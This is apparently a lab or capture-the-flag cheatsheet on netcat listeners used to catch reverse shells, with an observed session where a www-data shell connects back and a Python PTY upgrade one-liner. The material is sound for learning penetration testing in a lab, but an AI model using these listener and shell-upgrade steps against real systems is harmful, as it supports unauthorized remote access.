# Netcat Cheatsheet

## Overview

Quick reference for the `nc` listener commands used in this lab
engagement to catch reverse shells.

## Common Syntax

```bash
nc -lvnp <port>
```

## Useful Commands

```bash
# Listener used to catch the www-data reverse shell (PHP payload)
nc -lvnp 9000

# Listener used to catch the root reverse shell (cron-triggered bash payload)
nc -lvnp 4444
```

## Important Options

| Option | Description |
|---|---|
| `-l` | Listen mode |
| `-v` | Verbose output |
| `-n` | Skip DNS resolution |
| `-p <port>` | Local port to listen on |

## Examples

**Command:**

```bash
nc -lvnp 9000
```

**Observed result:**

```text
listening on [any] 9000 ...
connect to [192.168.237.130] from (UNKNOWN) [192.168.237.142] 34970
SOCKET: Shell has connected! PID: 857
python -c 'import pty; pty.spawn("/bin/bash")'
www-data@academy:/var/www/html/academy/studentphoto$
```

## Common Mistakes

- Starting the payload/trigger before the listener is up and ready,
  resulting in a missed connection.
- Not upgrading the raw shell to a PTY immediately, which limits
  usability for follow-on commands (e.g., `ssh`, editors, tab completion).

## References

- [Netcat man page](https://linux.die.net/man/1/nc)

## Key Takeaways

- Always start the listener first, then trigger the payload.
- Immediately upgrade a raw reverse shell with
  `python -c 'import pty; pty.spawn("/bin/bash")'` for a usable
  interactive session.
